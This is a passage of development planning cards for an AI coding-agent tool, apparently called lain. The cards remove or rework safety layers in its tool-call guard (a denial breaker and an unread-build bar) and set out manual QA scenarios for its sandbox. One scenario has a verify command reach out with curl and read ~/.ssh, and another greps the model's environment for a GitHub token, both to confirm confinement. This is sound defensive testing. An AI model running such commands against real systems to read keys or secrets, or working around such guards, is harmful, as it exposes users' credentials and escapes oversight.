(`exec_flags.rb:52-54`) and the `cli_spec.rb:395` example. What stays: `DenialBreaker.for(arm)` answering
`Off` or `EscalateOnly`, each with `maps_deny?`.

**Stop and report if:**
- `Bench::ApprovalReplay` takes `denials: %i[off]` and a `:breaker` column (`approval_replay.rb:42-52,258-300,394`);
  a replay arm named `breaker` in a stored report must fail loudly, not silently drop. The approval-replay specs
  must stay green after the column is narrowed.
- `JudgePrefetch` comments (`judge_prefetch.rb:13`) and `docs/devs/architecture.md:798,1217` name the breaker.
  `architecture.md` is shared: hand the 2 line edits to the main session.
- The tripwire (stage 2a) replaces the breaker's "stop asking the judge about a requester" role; this card removes
  it earlier on purpose, because it never fired.

---

### T69: Delete `BarUnreadBuild`       [risk: medium]

**Depends on:** T67 (shares `spec/lain/cli/tool_guard_spec.rb`); also after T1 (they edit the same files; order set at assembly)
**Files:** `lib/lain/middleware/bar_unread_build.rb`, `lib/lain/cli/tool_guard.rb`,
`spec/lain/middleware/bar_unread_build_spec.rb`, `spec/lain/cli/tool_guard_spec.rb`
**Reuse:** `Shell::Executable::Fresh` and `automatic_approval_barred?` stay (`TripwireStop` and
`WithholdAutomaticOutput` use them: `middleware/tripwire_stop.rb:42`, `middleware/withhold_automatic_output.rb:118`)
**Shared-file wiring:** hand back the edits this card describes to `planning/qa/scenarios/bash-confinement.md` (shared).
**Reachable from:** deleted code. Built at `CLI::ToolGuard#unread_build` (`tool_guard.rb:701`), which the stack list at
`tool_guard.rb:695` includes. Proof: 0 firings in 1,876 calls (`ladder-usage.md:92`)

**Acceptance criteria**

```gherkin
Scenario: a build after an unreadable command is judged by the ladder alone
  Given a lineage that ran a command lain could not read, then a `cargo build`
  When the call reaches the stack
  Then no unread_build escalation is journaled and the gate's own rung decides
```
Spec file: `spec/lain/cli/tool_guard_spec.rb`

```gherkin
Scenario: the stack no longer holds the layer
  Given the production tool guard stack
  When its middleware classes are listed
  Then BarUnreadBuild is absent and RememberedDenials and the Gate are in their old order
```
Spec file: `spec/lain/cli/tool_guard_spec.rb`

**Stop and report if:**
- `inputs.fresh`, `inputs.granting` and `inputs.secrets` were read by `BarUnreadBuild` and maybe nobody else;
  remove any input only it read, and say which. `Observers` still fold `Fresh` for the tripwire signals.
- `bash-confinement.md:200` ("Automated by `bar_unread_build_spec.rb`...") and its surrounding scenario describe the
  bar; rewrite the scenario to say a build after an unreadable command parks only by the ladder's own rules.
- The `escalation` record's `rung: unread_build` value: grep `unread_build` in `lib/` found only `tool_guard.rb` at this SHA;
  confirm no reader of journals names the rung.
- `measurement.md:88` counts this class in the ApprovalReplay baseline. Replays recorded before this card change
  their baseline; say so in the commit.

---

### T210: Delete Bench::LandingMetrics          [risk: low]

**Depends on:** none
**Files:** `lib/lain/bench/landing_metrics.rb`, `spec/lain/bench/landing_metrics_spec.rb`
**Reuse:** none
**Shared-file wiring:** none
**Reachable from:** deleted code: nothing in `lib/`, `bin/` or `exe/` constructs `Bench::LandingMetrics` (64 lib lines, 89 spec lines, landed in 5219dd7a3 and never wired to a command)

**Acceptance criteria**

```gherkin
Scenario: the unwired bench fold is gone
  Given HEAD after this card
  When `grep -rn "LandingMetrics\|landing_metrics" lib spec bin exe` runs
  Then it prints nothing
  And `bundle exec rspec spec/zeitwerk_spec.rb` passes
```
Spec file: `spec/zeitwerk_spec.rb`

**Stop and report if:**
- Any file outside the 2 above names `LandingMetrics`, including a bench CLI subcommand or a `planning/qa/scenarios/` step that runs it.
- `Compare::Stats` or another lib file requires a method only `landing_metrics.rb` defines.

### Q1: Manual pass over stage 0a          [risk: medium]

**Depends on:** every stage 0a card (`cards-0a.md`); the checks below lean on T1, T2, T6, T42 to T44, T51, T53 to T56, T59, T62
**Files:** none; findings go to `planning/qa-findings-sandbox-first-0a.md` (new, written by the main session)
**Reuse:** `/manual-qa`, `planning/qa/README.md` (subjects and models), the scenarios the 0a cards edited
**Shared-file wiring:** none
**Reachable from:** the real `exe/lain` from this checkout, run by the main session and the user

**Acceptance criteria**

```gherkin
Scenario: landing pins its git identity
  Given a lease with a committed change, GIT_AUTHOR_NAME exported, and a global git config with commit.gpgsign true and a core.hooksPath that prints a marker
  When `lain land` runs
  Then the landed commit carries the upstream repo's identity, no pinentry prompt appears, and the marker hook does not run

Scenario: model bash carries no GitHub token
  Given a chat with a github account configured
  When the model runs `env | grep -c GH_TOKEN`
  Then it prints 0

Scenario: undo restores disk bytes
  Given a CRLF file under `text=auto` that a turn edits
  When `/undo` runs
  Then the file's bytes match the pre-turn bytes, CRLF included

Scenario: a versioned interpreter is held to the lease rule
  Given a lease where the model wrote `run.py`
  When the model runs `python3.14 run.py`
  Then the call parks as running code the lease wrote

Scenario: verify runs boxed
  Given a landing whose verify command tries `curl https://example.com` and reads `~/.ssh`
  When the verifier runs
  Then both fail inside the box and the verify verdict names the refusal
```
Spec file: none; the check is the user's pass with `/manual-qa`, recorded in the findings file

**Stop and report if:**
- A scenario needs a model or binary the box lacks (`planning/qa/README.md`).
- Any finding is a regression in a landed card: it becomes an F-card at the end of the stage 0a plan, and Q3 waits on it.
